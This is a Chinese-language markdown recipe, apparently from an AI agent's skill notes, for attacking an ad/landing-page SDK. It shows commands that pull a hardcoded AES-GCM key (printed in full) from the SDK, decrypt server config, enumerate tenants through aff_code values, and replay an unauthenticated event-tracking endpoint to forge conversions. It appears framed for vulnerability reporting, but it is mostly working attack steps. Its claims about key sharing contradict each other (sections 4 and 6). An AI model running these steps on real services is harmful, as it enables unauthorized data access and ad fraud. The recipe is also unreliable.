# `lasting_data` 解密配方（AES-256-GCM，硬编码 key）

## 1. 从 SDK 里拿 key

```bash
mkdir -p hgweb && cd hgweb
curl -s "https://<落地域>/assets_site1/js/landing-sdk-v1.0.0.js" -o sdk.js
grep -oE '_secondGcmKeyBase64="[^"]+"' sdk.js
# → this._secondGcmKeyBase64="en1BNo0VBrN/zi+mI2LO7E9W40ehCBYwC+frBn8s3rQ="
```

key 名可能变体：`_secondGcmKeyBase64` / `_gcmKey` / `configKey`。搜 `Gcm`、`AES-GCM`、`decrypt` 更快。

## 2. 拿密文

```bash
curl -s "https://<落地域>/www/api/v1/download/report-config?aff_code=<码>&tpl=B"
```

`lasting_data` 字段就是密文（同文件里 `encryption_key`/`encryption_iv` 是**另一套**，解不开它，见 SKILL 坑条目）。

## 3. 解密

```python
import base64, json
from Crypto.Cipher import AES

KEY = base64.b64decode("en1BNo0VBrN/zi+mI2LO7E9W40ehCBYwC+frBn8s3rQ=")   # 32B
raw = base64.b64decode(cfg["lasting_data"])
iv, ct = raw[:12], raw[12:]                      # 12B IV 前缀
pt = AES.new(KEY, AES.MODE_GCM, nonce=iv).decrypt_and_verify(ct[:-16], ct[-16:])
print(json.dumps(json.loads(pt), indent=1, ensure_ascii=False))
```

失败分支：`MAC check failed` = key 不对或 IV 长度不对（试 16B IV 前缀 + CBC）；
`密文过短`（<28B）= 不是这个字段。

## 4. 一次解多个租户

`aff_code` 是不同的渠道码，同一落地域下往往能枚举出多套 `click_app_id`：

```bash
for c in ad3vu ad3vv ad3vw; do
  curl -s "https://<落地域>/www/api/v1/download/report-config?aff_code=$c&tpl=B" | head -c 300; echo
done
```

返回的 `click_app_id` 不同 → 不同租户/不同广告账户；`lasting_data` 仍用同一把硬编码 key 解（key 在 SDK 里，与租户无关）。

## 5. 结果怎么用

解出的 `domainList` 里裸 IP:端口 的组合直接拿去重放：

```bash
curl -s -X POST 'https://<IP>:15212/api/eventTracking/batchReport.json' \
  -H 'Content-Type: application/json' -d '[{"app_id":"DX-161","uid":"","channel":"ug-hgdjapp"}]'
# → {"data":null,"code":0,"msg":"success"}
```

无鉴权、无 nonce、可重放 = 可伪造转化。上报时按「未授权写入 + 数据完整性」定性。

## 6. 同一家族的共用性

同一运营商的不同内容 App 会共用这套 SDK，但**同一套代码换租户会换 key**：
一个租户的 `lasting_data` 用另一个租户落地页的 key 解不开是正常现象，不是配方错。
真正通用的是公式和接口形态，不是密钥本身。
